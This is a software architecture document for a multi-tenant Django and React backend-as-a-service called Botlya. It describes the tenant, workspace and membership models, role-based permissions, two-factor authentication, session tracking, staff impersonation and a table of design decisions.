# Architecture

## Overview

Botlya is a multi-tenant SaaS — "Backend as a Service for websites." Each client (tenant) gets isolated data, users, permissions, and API access.

## Tech Stack

- **Backend:** Django 6.0, Django REST Framework, PostgreSQL 17
- **Frontend:** React 19, TypeScript, Vite 8, Tailwind CSS 4, shadcn/ui, Zustand, React Router 7, react-hook-form + zod (forms)
- **Infrastructure:** Docker Compose (db, backend, frontend services)
- **Auth:** Django Allauth + django-axes (brute force protection: 5 attempts/30 min per user+IP). `User.USERNAME_FIELD = "email"`; `username` is an optional, non-unique display handle.

## Project Structure

```
botlya/
├── backend/
│   ├── config/           # Django project settings
│   │   ├── settings.py   # Environment-based config (django-environ)
│   │   ├── urls.py
│   │   ├── wsgi.py
│   │   └── asgi.py
│   ├── core/             # Shared utilities
│   │   ├── mixins.py     # TenantMixin, WorkspaceMixin, TimeStampedMixin
│   │   ├── permissions.py # DRF role-based permissions
│   │   ├── viewsets.py   # TenantViewSetMixin, WorkspaceViewSetMixin
│   │   └── apps.py
│   ├── tenants/          # Tenant model, workspaces, branches, middleware
│   │   ├── models.py     # Tenant, TenantProfile, Workspace, TenantBranch
│   │   ├── signals.py    # Auto-create default workspace on Tenant creation
│   │   ├── middleware.py # TenantMiddleware (injects request.tenant, request.workspace)
│   │   ├── admin.py      # TenantProfile inline, TenantBranch admin
│   │   └── tests/
│   ├── accounts/         # Custom User model
│   │   ├── models.py     # User (AbstractUser, USERNAME_FIELD="email") + UserManager
│   │   ├── admin.py      # UserAdmin + WorkspaceMembershipInline
│   │   └── tests/
│   ├── products/         # Products, categories, images
│   │   ├── models.py     # Category, Product, ProductImage
│   │   ├── admin.py      # ProductImage inline in ProductAdmin
│   │   └── tests/
│   ├── pages/            # Hierarchical static pages with blocks
│   │   ├── models.py     # Page, PageBlock
│   │   ├── admin.py      # Page admin with PageBlock inline
│   │   └── tests/
│   ├── services/         # Service catalog
│   │   ├── models.py     # ServiceCategory, Service, ServiceBlock
│   │   ├── admin.py      # Service admin with ServiceBlock inline
│   │   └── tests/
│   ├── bookings/         # Calendar and reservations
│   │   ├── models.py     # Availability, AvailabilityOverride, Appointment
│   │   ├── slots.py      # Slot calculation logic
│   │   ├── admin.py
│   │   └── tests/
│   ├── billing/          # Plans, subscriptions, API keys
│   │   ├── models.py     # Plan, Subscription, APIKey
│   │   ├── authentication.py # APIKeyAuthentication
│   │   ├── throttling.py # PlanRateThrottle
│   │   ├── limits.py     # Plan limit validation
│   │   ├── admin.py
│   │   └── tests/
│   ├── api/              # REST API endpoints
│   │   ├── serializers.py # All DRF serializers
│   │   ├── viewsets.py   # All viewsets with tenant isolation
│   │   ├── views_auth.py  # Login, logout, me, forgot/reset password
│   │   ├── views_dashboard.py # Dashboard stats + recent activity
│   │   ├── views_public.py # Public read-only endpoints (no auth)
│   │   ├── urls.py       # Router config + Swagger/ReDoc
│   │   └── tests/
│   ├── blog/             # Blog posts and categories
│   │   ├── models.py     # PostCategory, Post
│   │   ├── admin.py      # Post admin with filters
│   │   └── tests/
│   ├── manage.py
│   └── requirements.txt
├── frontend/
│   ├── src/
│   │   ├── components/
│   │   │   ├── blocks/       # Shared block system (BlockRenderer, BlockListEditor, LinkPicker)
│   │   │   ├── layout/       # Header, Sidebar, WorkspaceRail, Breadcrumb
│   │   │   ├── auth/         # AuthGuard, AuthLayout
│   │   │   └── ui/           # shadcn/ui primitives
│   │   ├── pages/
│   │   │   ├── pages/        # Pages CMS (tree, editor, blocks)
│   │   │   ├── services/     # Services CRUD (list, editor, blocks, categories)
│   │   │   └── public/       # Public routes (service catalog, detail)
│   │   ├── lib/              # API clients (auth, pages, services, dashboard, etc.)
│   │   ├── stores/           # Zustand stores (auth, workspace, sidebar)
│   │   ├── config/           # Navigation config
│   │   ├── i18n/             # Translations (en, es)
│   │   └── router.tsx        # All routes (auth, dashboard, public)
│   └── Dockerfile
├── docs/
│   ├── ARCHITECTURE.md   # This file
│   └── plans/            # Implementation plans per ClickUp task
├── docker-compose.yml
├── .env.example
└── .env                  # Local only, not committed
```

## Key Patterns

### Abstract Mixins (core/mixins.py)

Three abstract mixins:
- **`TimeStampedMixin`** — provides `created_at` and `updated_at`
- **`TenantMixin`** — provides `tenant` FK to Tenant. Used by models scoped to the tenant level (Workspace, TenantBranch).
- **`WorkspaceMixin`** — provides `workspace` FK to Workspace. Used by all content models (Product, Page, Post, Service, etc.).

```python
# Tenant-level model
class Workspace(TenantMixin, TimeStampedMixin):
    name = models.CharField(max_length=255)

# Workspace-level content model
class Product(WorkspaceMixin, TimeStampedMixin):
    name = models.CharField(max_length=255)
    # workspace, created_at, updated_at are inherited
```

### Workspace Model (tenants/models.py)

A Workspace is an isolated content scope within a Tenant. One tenant can have multiple workspaces (e.g., two websites). All content models belong to a workspace, not directly to a tenant. A default workspace named "Default" is auto-created via `post_save` signal when a Tenant is created.

```
Tenant (client/org)
├── Workspace A ("Website 1")  ← products, pages, blog, bookings, API keys
├── Workspace B ("Website 2")  ← products, pages, blog, bookings, API keys
├── Subscription               ← tenant-scoped (billing)
└── TenantBranch               ← tenant-scoped
```

### Multi-tenant via memberships

`tenants.TenantMembership(user, tenant, is_owner, branch)` is the source of truth for "which tenants a user belongs to". A user can hold memberships in any number of tenants simultaneously — the previous `User.tenant` FK + `User.is_tenant_owner` boolean were removed in ticket 86c9qg28d. Two sibling models now define a user's place in the system:

- `tenants.TenantMembership` — one row per `(user, tenant)`. `is_owner=True` grants cross-workspace authority within that specific tenant (billing, workspace CRUD, invites). `branch` ties the user to a `TenantBranch` of that tenant.
- `tenants.WorkspaceMembership` — one row per `(user, workspace)`, carrying the workspace role (`admin`/`editor`/`viewer`).

`request.tenant` is resolved by `TenantMiddleware` from `request.user.active_workspace.tenant`. If the user has no active workspace yet (mid-login or just unlinked) the middleware falls back to "the user's single `TenantMembership`" when exactly one exists. `request.tenant_membership` is cached on the request so per-tenant authority checks (`is_tenant_owner`, owner gates) don't repeat the lookup. `User.email` stays globally unique — login is unchanged.

Use cases supported today:

- **A client owns multiple businesses under one billing relationship** (e.g. one owner, three restaurants): one tenant for the client, one workspace per restaurant. The owner gets a `TenantMembership(is_owner=True)` for that tenant and `WorkspaceMembership(admin)` in each workspace.
- **A user holds accounts in unrelated tenants** (e.g. agency working for two different clients): the same `User` row gets one `TenantMembership` per tenant. The active workspace anchors `request.tenant` to whichever tenant they are currently looking at. The SPA tenant switcher (separate ticket) lets them flip between tenants without logging out.
- **Removing a user from a tenant** drops the `TenantMembership` plus every `WorkspaceMembership` of theirs in workspaces of that tenant. Other tenants the user belongs to are preserved. The auth record stays alive — they can still log in to their remaining tenants.

Backwards-compatible read-only properties on `User` (`tenant`, `tenant_id`, `is_tenant_owner`) resolve via `User.resolved_tenant()` so the migration path inside the codebase is incremental — writers (`save(update_fields=...)`, ORM updates) MUST use `TenantMembership` directly.

Email is the unique identifier. `User.username` is left as Django's default field but is **not used for authentication** — `api/views_auth.py:login_view` reads the SPA's email field and calls `authenticate(email=email_value, ...)`, which allauth's `AuthenticationBackend` resolves via `ACCOUNT_LOGIN_METHODS = {"email"}`. Two users named "Jorge" can coexist with different emails; the username field is only a display handle.

#### Three IDs on User — when to use which

| Field | Type | Public? | Mutable? | Purpose |
|---|---|---|---|---|
| `User.id` | UUID | **No** | No | Internal FK across the schema (memberships, audit log, etc.). Tenant membership lives in `TenantMembership(user, tenant)` rows — there is no longer a `User.tenant` FK |
| `User.email` | Email | Yes | Yes (verification flow) | Login + identity |
| `User.public_id` | `BTL-XXXXXX` | **Yes** | No (write-once at create) | Customer number — shown in `/profile`, used by support, embeddable in invoices, future external integrations |

The split exists because the FK ID and the public ID have opposite security requirements: the FK ID needs to stay internal (otherwise enumeration / cross-endpoint pivoting becomes easier), while the public ID is meant to be shared. A separate column for each role keeps both clean. `external_id` is reserved for future integration foreign keys (Stripe customer id, etc.).

### Email verification

Self-service email change ships as a two-step verification flow built on top of allauth's `EmailAddress` + `EmailConfirmation` models. The same machinery is reused if/when public signup verification is enabled:

- `POST /api/auth/me/email/` creates a pending (unverified) `EmailAddress` and sends a confirmation email via the template at `backend/templates/account/email/email_confirmation_*.txt`.
- The mail link points to `<FRONTEND_URL>/confirm-email/<key>/` (overridden via `BotlyaAccountAdapter.get_email_confirmation_url` in `accounts/adapter.py`).
- `POST /api/auth/email/confirm/<key>/` is public, swaps `EmailAddress.primary`, updates `User.email`, deletes the old `EmailAddress` (no multi-email exposed today), and writes an `AuditLog` entry.
- `ACCOUNT_EMAIL_CONFIRMATION_HMAC = False` so each confirmation creates a DB row, allowing the SPA's pending banner to surface `sent_at`.

**To enable verification on signup later**: set `ACCOUNT_EMAIL_VERIFICATION = "mandatory"` in `config/settings.py`. The mail template, confirmation endpoint, and `/confirm-email/:key` SPA page are already in place — only an SPA signup form needs to be added.

### Two-factor authentication

Optional TOTP via `django-otp` (TOTPDevice for the authenticator + StaticDevice for hashed single-use recovery codes). The login flow splits in two when 2FA is on:

1. `POST /api/auth/login/` with email + password returns `202 { requires_otp, otp_token }` (signed, 15-min TTL) instead of completing.
2. SPA submits `POST /api/auth/login/otp/` with the token + 6-digit code (or a 10-char recovery code). Backend verifies and creates the session.

Three enforcement levels:
- **Individual opt-in**: any user enables from `/profile`.
- **Tenant**: tenant owner toggles `Tenant.require_2fa` from `/settings`. All members are forced to enroll at next login (the gate returns `requires_2fa_setup` with a `setup_token`; SPA mounts the forced setup modal).
- **Platform**: Django staff flips the same field via `/admin/tenants/tenant/`.

**Social login (Google) is gated** by `BotlyaSocialAccountAdapter.pre_social_login` — when the resolved user has 2FA on (or the tenant requires it), the adapter raises `ImmediateHttpResponse` redirecting to `/login?otp_token=…` (or `?setup_token=…`) instead of completing the SSO. The SPA reads the query param and enters the corresponding step. Otherwise Google would silently bypass the 2FA gate that lives in `views_auth.login_view`.

**Hijack bypasses 2FA** intentionally: `/hijack/acquire/` calls Django's `login()` directly without our login_view, so staff can still help users locked out of their phone. Recovery path for the locked-out user is `/admin/otp_totp/totpdevice/` (delete the device to disable 2FA for that user).

**Brute-force protection** for the OTP step reuses the axes lockout budget — failed `/login/otp/` attempts emit the same `user_login_failed` signal as failed passwords, so they share the 5-fails / 30-min compound `(email, ip)` lockout.

### Session shadow table

`UserSession` (`user_sessions/models.py`) mirrors `django_session` with extra metadata (User-Agent, IP, last activity, hijack flag) that the SPA's "Active sessions" UI surfaces in `/profile`. The authoritative session lifecycle still lives in `django_session`; the shadow table is filled and pruned via:

- **Login signal** (`user_logged_in`) — creates the row, captures UA / IP / hijack flag.
- **Logout signal** (`user_logged_out`) — deletes the row.
- **Activity middleware** (`UserSessionActivityMiddleware`) — updates `last_activity_at` on each authenticated request, throttled in-process to once per `USER_SESSION_ACTIVITY_THROTTLE_SECONDS` (default 60s). The throttle cache is per-process, so under multi-worker production each worker can write up to once per window per session — acceptable load. Move to a shared cache (Redis) if it ever becomes a bottleneck.
- **`prune_expired_sessions` management command** — removes rows whose `session_key` is no longer in `django_session` (orphans). Scheduled via cron — see ticket `86c9q4u5z` for the prod cron entry.

The list endpoint (`GET /api/auth/me/sessions/`) joins with `django_session` so orphans are invisible in the UI even before the cron runs. Hijack-acquired sessions are filtered out of the user-facing list (still visible in `/admin/user_sessions/usersession/` for staff investigations).

Cross-user views for tenant owners / workspace admins are explicitly out of scope for v1; if needed, they ship via a separate "Tenant member management" ticket.

**Multi-tenant support landed in ticket 86c9qg28d**: `User.tenant` was replaced by `tenants.TenantMembership`, `TenantMiddleware` resolves `request.tenant` from `user.active_workspace.tenant`, and `IsTenantOwner` reads `TenantMembership.is_owner` for the resolved tenant. See the "Multi-tenant via memberships" section above.

### Tenant Middleware

`TenantMiddleware` runs after `AuthenticationMiddleware`. It injects `request.tenant`, `request.workspace`, and `request.role` from the authenticated user. `request.role` is the user's role for the *currently active* workspace (resolved from `WorkspaceMembership`), cached on the request to avoid repeated DB hits across permission checks. All three are `None` for anonymous users or users missing the corresponding binding.

### Roles & Permissions

Three independent scopes — each gates different operations.

```
Platform        Django built-ins:           is_superuser (Botlya team), is_staff (admin access)
Tenant          TenantMembership.is_owner   — cross-workspace authority within a tenant (per-tenant)
Workspace       WorkspaceMembership.role    — content authority per workspace
                                              ∈ {admin, editor, viewer}
```

#### Workspace role matrix

| Action | viewer | editor | admin |
|---|:-:|:-:|:-:|
| Read content (Pages, Products, Posts, Services, Bookings, Categories) | ✓ | ✓ | ✓ |
| Create / update content |  | ✓ | ✓ |
| Delete content |  |  | ✓ |
| Edit workspace settings (locales, default_locale, …) |  |  | ✓ |
| Manage memberships of this workspace |  |  | ✓ |
| Read API keys |  | ✓ | ✓ |
| Create / revoke API keys |  |  | ✓ |

Tenant-level actions (gated by `User.is_tenant_owner`, **not** by workspace role):
- Create / delete workspaces inside the tenant
- Invite new users to the tenant
- Manage plan / billing / subscription
- Edit tenant profile

#### DRF permission classes (core/permissions.py)

- `IsSuperAdmin` — platform staff (`is_staff=True AND tenant=None`).
- `IsTenantOwner` — `User.is_tenant_owner=True`. Used for tenant-scoped mutations (workspace CRUD, billing, member invites).
- `IsTenantAdmin` / `IsTenantEditor` / `IsTenantViewer` — workspace-level gates. Drop the legacy `superadmin` value: `IsTenantAdmin` allows only `admin`, etc.
- `IsTenantMember` — any authenticated user with a tenant.
- Staff users bypass all tenant/workspace checks.
- **Tenant owners bypass workspace-level checks too** (`IsTenantViewer/Editor/Admin`) — they have authority over every workspace in their tenant without needing a per-workspace `WorkspaceMembership`. The `tenants/0004_backfill_owner_memberships` data migration also adds explicit admin memberships for every (tenant_owner × active workspace) pair as a defense-in-depth.
- **Two-layer auth**: `has_permission` reads `request.role` (the active workspace's role) — used for list / create. `has_object_permission` reads the *instance's* workspace via `_obj_workspace(obj)` (which walks `.workspace` directly, or hops through `.page` / `.service` / `.product` / `.post` / `.block` for nested rows, and recognizes a `Workspace` passed as `obj`) and consults `WorkspaceMembership` for that workspace — used for retrieve / update / destroy / custom actions. Staff and tenant_owner bypasses apply at both layers.

### ViewSet Mixins (core/viewsets.py)

- **`TenantViewSetMixin`** — enforces tenant isolation. Filters by `request.tenant`, auto-sets tenant on create. Used for tenant-scoped models (TenantBranch, Subscription).
- **`WorkspaceViewSetMixin`** — splits behavior by action:
  - **list**: filters by `request.workspace` (the active workspace, modulo `?workspace=<id>` overrides). The SPA is one-workspace-at-a-time by design.
  - **detail / custom actions**: returns the queryset unfiltered; access is gated by `has_object_permission` against the row's workspace, so multi-workspace users can act on a resource in any workspace they belong to without first switching active workspace.
- Both mixins use `_resolve_workspace(request)` / `_resolve_tenant(request)` which accept a `?workspace=<id>` / `?tenant=<id>` query param: **any caller** (staff, tenant_owner of the workspace's tenant, or a member with a `WorkspaceMembership`) can pin a request to a specific workspace; foreign IDs are rejected with a `ValidationError` so non-staff cannot fish for arbitrary workspace data.

Custom @action methods that operate on a single instance (e.g. `restore`, `permanent`, `translate` on Page/Service/Block/Category/Product/Post) look up the row by pk only and call `self.check_object_permissions(request, instance)` to invoke `has_object_permission` against the row. Listing-style actions (`trash`) keep the list-scope semantics described above.

### Environment Configuration

All sensitive and environment-specific values are read via `django-environ` from `.env`. See `.env.example` for available variables.

## Apps

| App | Status | Description |
|-----|--------|-------------|
| `core` | Implemented | Shared mixins, permissions, and viewset utilities |
| `tenants` | Implemented | Tenant, Workspace model, middleware, admin |
| `accounts` | Implemented | Custom User model — auth identity + `active_workspace`. Tenant membership + ownership live in `tenants.TenantMembership` (post 86c9qg28d); per-workspace roles in `tenants.WorkspaceMembership` |
| `products` | Implemented | Products, categories, and product images |
| `pages` | Implemented | Hierarchical static pages with block-based content (Page + PageBlock) |
| `blog` | Implemented | Blog posts with categories, featured flag, and scheduled publishing |
| `api` | Implemented | REST endpoints with DRF, drf-spectacular docs, nested routers |
| `billing` | Implemented | Plans, subscriptions, API keys, rate limiting, plan limits |
| `services` | Implemented | Service catalog: Service, ServiceCategory, ServiceBlock (block-based landing pages per service) |
| `bookings` | Implemented | Calendar/reservations: availability, overrides, appointments, slot calculation |
| `team` | Implemented | Tenant + workspace member management: members CRUD, invite tokens (7-day TTL), accept-invite flow with tenant 2FA enforcement, AuditLog entries for every mutation |

## Decisions

| Decision | Rationale |
|----------|-----------|
| Workspace model (Tenant → Workspace 1:N) | Allows one client to have multiple isolated content scopes (e.g., two websites) under a single billing tenant |
| Content models use WorkspaceMixin | All content (products, pages, posts, services, etc.) is scoped to workspace, not directly to tenant |
| Default workspace via post_save signal | Every new tenant automatically gets a "Default" workspace |
| User has both tenant + workspace FKs | Tenant for identity/billing, workspace for active content scope. Per-workspace role lives in `WorkspaceMembership` (one row per (user, workspace)); cross-workspace authority lives in `User.is_tenant_owner` |
| WorkspaceMembership instead of User.role | Same user can hold different roles in different workspaces of the same tenant (Slack/Notion/Figma pattern). `User.role` was removed in favor of per-(user, workspace) rows; `superadmin` was dropped (collapsed into Django's `is_superuser` for platform and `User.is_tenant_owner` for tenant-scoped authority) |
| WorkspaceViewSet filters by membership | Users only see workspaces where they have a membership (not all workspaces of their tenant). Activate endpoint validates membership before switching the active workspace |
| WorkspaceViewSetMixin for content APIs | Mirrors TenantViewSetMixin but filters/assigns by workspace |
| WorkspaceAdminMixin for content admin | Mirrors TenantAdminMixin but filters/assigns by workspace |
| Plan limits count across all workspaces | Billing is per-tenant, resource counts aggregate across workspaces |
| Shared DB, tenant FK | Simpler than schema-per-tenant; sufficient for initial scale |
| `django-environ` | Clean env-based config, supports DATABASE_URL |
| Lazy FK in TenantMixin (`"tenants.Tenant"`) | Avoids circular imports, works with Django's lazy loading |
| Django 6.0 | Latest stable version at project init |
| Tenant.slug auto-generated | Slugify from name on save, allows custom override |
| TenantMiddleware after Auth | Needs authenticated user to resolve tenant |
| TenantProfile (OneToOne) | Unique business data (tax_id, fiscal_address, logo) separated from core Tenant model |
| TenantBranch (FK) | Supports both physical branches and internal departments via `type` field |
| User.tenant nullable | Platform superusers exist without a tenant |
| User.branch optional (SET_NULL) | Users can be associated with a branch/department |
| AUTH_USER_MODEL = accounts.User | Custom user from the start, avoids mid-project migration issues |
| Django Allauth | Handles authentication, email verification, social auth |
| App renamed: catalog → products | More generic, covers products and menu items |
| ProductImage as separate model | Supports multiple images per product with ordering and cover flag |
| Slug unique per tenant (Category, Product) | Same slug allowed across different tenants |
| Pages separate from Blog | Pages are hierarchical/static (navigation), Blog is chronological (feed) — different query patterns and admin UX |
| Page.parent self-referential FK (SET_NULL) | Enables unlimited nesting depth; children become root pages if parent is deleted |
| PageBlock with JSONField + ImageField | Block-based content system — flexible JSON per block type, Django-managed image uploads |
| Blog PostCategory separate from Product Category | Different domains (tech/news vs electronics/clothing), keeps apps independent |
| Post.status choices (draft/published/scheduled) | More flexible than boolean is_published, supports scheduled publishing |
| Post.author optional (SET_NULL) | Posts survive user deletion |
| IsSuperAdmin = platform staff without tenant | Reserved for the Botlya team operating the platform; distinct from per-tenant authority (`User.is_tenant_owner`) and per-workspace roles (`WorkspaceMembership.role`) |
| TenantViewSetMixin for all tenant-scoped ViewSets | Centralizes tenant filtering and auto-assignment, prevents data leaks |
| Staff bypass on permissions and viewsets | `is_staff` users bypass tenant checks; see all data or filter by `?tenant=<id>` |
| Staff platform mode in SPA + StaffBanner | `_user_payload` exposes `is_staff` to the frontend. `canView/canEdit/canDelete/canManageWorkspace` and `isTenantOwner` all return `true` for staff users (god-mode in the SPA). A persistent amber `<StaffBanner>` rendered in `DashboardLayout` makes the elevated session visible at all times |
| django-hijack for staff impersonation | `superusers_and_staff` permission check; `hijack.contrib.admin` adds the Hijack button on the User changelist; `/hijack/acquire/` and `/hijack/release/` endpoints land users in the SPA / back in admin via `HIJACK_LOGIN_REDIRECT_URL` and `HIJACK_LOGOUT_REDIRECT_URL`. `core/signals.py` connects `hijack_started`/`hijack_ended` to `core.AuditLog` so every impersonation leaves a row attributed to the hijacker. `_user_payload` reads `request.session["hijack_history"]` and surfaces `is_hijacked`, `hijacker_id`, `hijacker_email`; the frontend renders a destructive-tinted `<HijackBanner>` with a Stop impersonating button (POST to `/hijack/release/`). StaffBanner suppresses itself during a hijacked session so the two strips don't stack |
| Tenant owner bypass on workspace permission classes | `IsTenantViewer/Editor/Admin.has_permission` short-circuit when `request.user.is_tenant_owner=True`. Owners get full content authority across every workspace in their tenant without per-workspace memberships. Backfill migration (`tenants/0004_backfill_owner_memberships`) also creates explicit admin memberships idempotently |
| Object-level permissions for cross-workspace acts | `IsTenantViewer/Editor/Admin/IsTenantOwnerOrWorkspaceAdmin` expose `has_object_permission` that reads the row's workspace (via `_obj_workspace`) and checks `WorkspaceMembership` for that workspace, instead of `request.role` from the active workspace. Multi-workspace users (admin in A and editor in B with active=A) can update / restore / permanent / translate a resource in B without first switching active workspace; under the old model they got a misleading 404. `WorkspaceViewSetMixin.get_queryset` filters list by active workspace but returns unfiltered for detail/action so DRF's `check_object_permissions` can gate per-row. Custom @actions (`restore`, `permanent`, `translate`) on Page/Service/Block/Category/Product/Post and the four nested viewsets (`ProductImage`, `PageBlock`, `Availability`, `AvailabilityOverride`) do `self.check_object_permissions(request, parent_or_row)` after a pk-only lookup |
| `?workspace=<id>` for any caller | `_resolve_workspace` accepts the query param from staff (any workspace), tenant owners (any workspace in their tenant), and regular members (only workspaces they belong to). Foreign IDs raise `ValidationError`. Lets multi-workspace users pin a listing or a cross-workspace action to a specific workspace without switching active. `AuditLogViewSet` uses the helper directly |
| Tenant.plan moved to Subscription model | Plan is now a FK via Subscription (OneToOne to Tenant), not a CharField on Tenant |
| APIKeyAuthentication (Bearer token) | API keys authenticate requests and set request.tenant from the key's tenant |
| PlanRateThrottle | Throttles API requests per month based on tenant's subscription plan limits |
| Plan limits via check_plan_limit() | Utility function to validate resource counts against plan limits before create |
| Service.capacity for concurrent bookings | capacity=1 for 1:1 appointments, capacity=N for group/table bookings |
| Slot calculation considers overrides > weekly availability | AvailabilityOverride for a date takes precedence over Availability |
| Public booking via APIKey auth | /api/bookings/book/ uses Bearer token to resolve tenant, no session needed |
| Centralized API app | All serializers, viewsets, and URLs in one app for cohesion |
| TenantPermissionMixin (action-based) | Read=IsTenantViewer, Create/Update=IsTenantEditor, Delete=IsTenantAdmin |
| drf-nested-routers for child resources | ProductImages and PageBlocks are nested under their parent |
| drf-spectacular for API docs | Auto-generated OpenAPI 3.0, Swagger UI at /api/docs/, ReDoc at /api/redoc/ |
| Nested viewsets without pagination | Child resources (images, blocks) return all items, not paginated |
| Pinned dependency versions | All dependencies use exact versions (no `^` or `~` or ranges) in both `package.json` and `requirements.txt` to ensure reproducible builds |
| Inter font from Google Fonts CDN | Replaced self-hosted Geist with Inter loaded via Google Fonts CDN link in `index.html` |
| Prefer shadcn/ui over custom UI | Whenever a UI primitive (tooltip, dialog, dropdown, popover, sheet, etc.) is available in shadcn/ui, install it via `pnpm dlx shadcn@latest add <component>` and use it instead of building a custom one. Custom UI only when shadcn doesn't offer it. Reasons: accessibility, consistency, less surface to test |
| react-hook-form + zod for all forms | Every form uses `react-hook-form` with a `zod` schema (via `@hookform/resolvers/zod`) and the shadcn `Form` component. No manual `useState` per field, no manual validation. Validation messages go through i18n. Provides typed inference, accessibility (ARIA), and consistent error rendering |
| Service extracted from bookings to own app | Service is a catalog entity (name, price, duration, category). Bookings is operations (appointments, availability). Different domains, different evolution rates |
| Unified status field (draft/active/archived) | Replaces boolean `active` on Product, Page, Service. Richer lifecycle states, consistent across all catalog entities |
| Services have no blocks (refactor 86c9d78n3) | Service is pure bookable data. All block-based presentation lives on Pages. Previous ServiceBlock model was dropped in favor of linking a service-type Page per service. Service also no longer has `meta_title`/`meta_description` (SEO belongs on the landing Page) |
| Page.type + Page.linked_service | Page has a `type` field (`page` or `service`, extensible to `contact` etc.). A `type="service"` Page is required to have `linked_service` set. Partial unique constraint ensures at most one landing per service per locale. Service editor shows the landing Page via `service.linked_pages.filter(locale=…).first()` |
| Shared BlockRenderer/BlockEditor components | `frontend/src/components/blocks/` consumed only by Pages. Parameterized by block type config and API callbacks |
| Public API at /api/public/<tenant>/<workspace>/... | Tenant slug + workspace slug for unique resolution (workspace slug is not globally unique). No auth required, returns only active content |
| ServiceCategory as separate model | Mirrors products.Category pattern. Hybrid admin: dedicated page + inline create in Service editor |
| Generic LinkPicker for block editors | Shared `components/blocks/LinkPicker.tsx` accepts N link destinations via props. `useLinkDestinations` hook provides Pages + Services. Both Pages and Services block editors can link to any internal entity or custom URL. Old page-specific LinkPicker deleted |
| tenant_slug in auth me/login response | Added to support building public URLs (`/p/<tenant>/<workspace>/services/<slug>`) from the frontend without extra API calls |
| Multilingual content (Option B — canonical entity + translations table) | Every translatable content model uses a canonical entity (Page, Service, Product, Post, and all three categories) with a sibling `<Entity>Translation` table. The translation rows hold `locale`, `slug`, and all translatable text fields. Lookups use `UniqueConstraint(workspace, locale, slug)` on the translation table. Shared physical data (price, stock, duration, FKs) lives on the canonical. This replaces the earlier Option A (one-row-per-locale). Rationale: avoids duplicating structure across locales, makes adding a new locale to 30 pages × 5 locales a matter of 30 rows (not 150), lets fallbacks happen naturally |
| Blocks — shared structure + per-locale content | `PageBlock` is canonical (order, type, image, `enabled_locales`). `PageBlockTranslation` holds `content` (JSON) per locale. `enabled_locales` is an `ArrayField` — empty means "visible in all workspace locales"; a restricted list limits which locales render the block. On public render, blocks are filtered by `current_locale in enabled_locales or enabled_locales == []`, and content falls back to `workspace.default_locale` when the target locale has no translation row (response exposes this via a `fallback_locales` map) |
| DeepL translate endpoint creates translation rows | `POST /api/{pages,services,products,posts}/:id/translate/ {locale, skip_translation?}` creates `<Entity>Translation` rows (plus `PageBlockTranslation` rows for pages), never clones the canonical entity. 409 `translation_exists` if a row already exists for `(entity, locale)`. `skip_translation=true` clones verbatim from the source translation. Translator module interface unchanged (`translate_batch(strings, src, tgt)`) |
| Workspace locale settings | `default_locale` and `supported_locales` on Workspace. Content lists default-filter by workspace locale. Translate/clone endpoint copies entity + blocks to target locale |
| Public URLs with locale | `/api/public/<tenant>/<workspace>/<locale>/services/` — locale-aware. Old URLs without locale fall back to workspace default_locale for backwards compat |
| URL-driven form/edit modals | Form and edit dialogs bind their open state to `?modal=<key>` (and optional `?modal_id=<id>` for entity-keyed modals) via the `useUrlModal` hook in `frontend/src/hooks/useUrlModal.ts`. Migrated: change-password, edit-profile-name, new-service-category, edit-service-category, edit-page-metadata, edit-block. Confirm-style dialogs (delete, deactivate-all, slug-warning, discard-edit, translate-failed) intentionally stay as local `useState` — they are ephemeral and not meaningful to deep-link |
| UUID primary keys | Every local model uses `UUIDField(primary_key=True, default=uuid.uuid4, editable=False)` as its `id`. Non-enumerable, globally unique, distribution-friendly, no sequential-count leakage via URLs. Admin API serializes `id` as a string — no shape change, just type. Third-party tables (axes, allauth, sessions, admin) keep their own int PKs — they reference our custom User via `AUTH_USER_MODEL` swappable. `translation_group` was already UUID. Public API clean-up (strip ids, use slugs in FKs) is separate — ticket 86c9e56q1 |
| Auto-translate via DeepL API | DeepL free tier (500k chars/month). `skip_translation=true` clones verbatim. On provider failure returns 502 `translation_failed` with no DB writes. Translator module exposes a minimal `translate_batch(strings, src, tgt)` interface so swapping providers (Google, Azure, LibreTranslate) is a single-function change. Post-Option-B refactor, the endpoint creates `<Entity>Translation` rows instead of cloning entities — see the multilingual decision row above |
| Dynamic Page blocks | New block types on PageBlock: `cta`, `booking`, `service_list`, `service_detail`. `booking` resolves its service from `Page.linked_service` (type="service") or explicit `service_id`. `service_list` renders service cards from a filter. `service_detail` renders the linked service's price/duration/booking CTA (only valid on `type="service"` pages). `service_detail` is validated server-side in PageBlockSerializer |
| Public API never exposes internal ids | Public (unauthenticated) responses strip all `id` fields and emit navigable FKs as `*_slug` (with `*_name` for display). Dynamic block content (`service_list`, `booking`, `service_detail`) is rewritten id→slug at serialization time — DB storage is unchanged, only the public payload is translated. Service-type pages are excluded from the public pages endpoint; their data is reached via `/services/<slug>/` + materialized `service_detail` blocks |
| Google login is invitation-only (no auto-signup) | `BotlyaSocialAccountAdapter` overrides `is_open_for_signup` and `pre_social_login` to block User-row creation when an unknown email arrives via Google OAuth. Settings: `SOCIALACCOUNT_AUTO_SIGNUP=False`. Unknown-email flow redirects to `<FRONTEND_URL>/login?error=not_invited` so the SPA can show a friendly message instead of Allauth's plain "Signup closed" page. The adapter has a commented-out branch ready to also accept pending Invite rows when ticket `86c9dh1wt` (team management) lands. Reasoning: invite-only access for a multi-tenant SaaS — random Gmail accounts must not auto-provision users with no tenant or business meaning |
| Audit log for lifecycle events | New `core.AuditLog` model captures user-initiated mutations on Pages, Services, Blog (Posts + categories), their translations, and PageBlocks. Wiring is explicit from viewsets (not signals) so only HTTP-driven actions are recorded; bulk ops, migrations, and the shell don't write entries. Action enum: `create / update / delete / restore / permanent_delete / translate`. The `translate` action records a single entry on the parent entity (`Page` / `Service` / `Post` / `PageBlock`) with target/source locale + provider in metadata; child translation rows created inside the flow are not individually logged. `update` records `metadata.changed_fields` (list of field names, no full diff). `object_repr` is captured at write-time so rows survive `purge_deleted` (FK to user/workspace use `SET_NULL`). Read endpoint `/api/audit-log/` is admin-only, workspace-scoped, supports filters `model_name`, `object_id`, `user`, `action`, `since`, `until`. Django admin registered as fully read-only (overrides `has_add/change/delete_permission` → False). Frontend "History" tab deferred. Out of scope: Products, Categories (products), ServiceCategory translate, Bookings, Workspaces, Memberships, Billing |
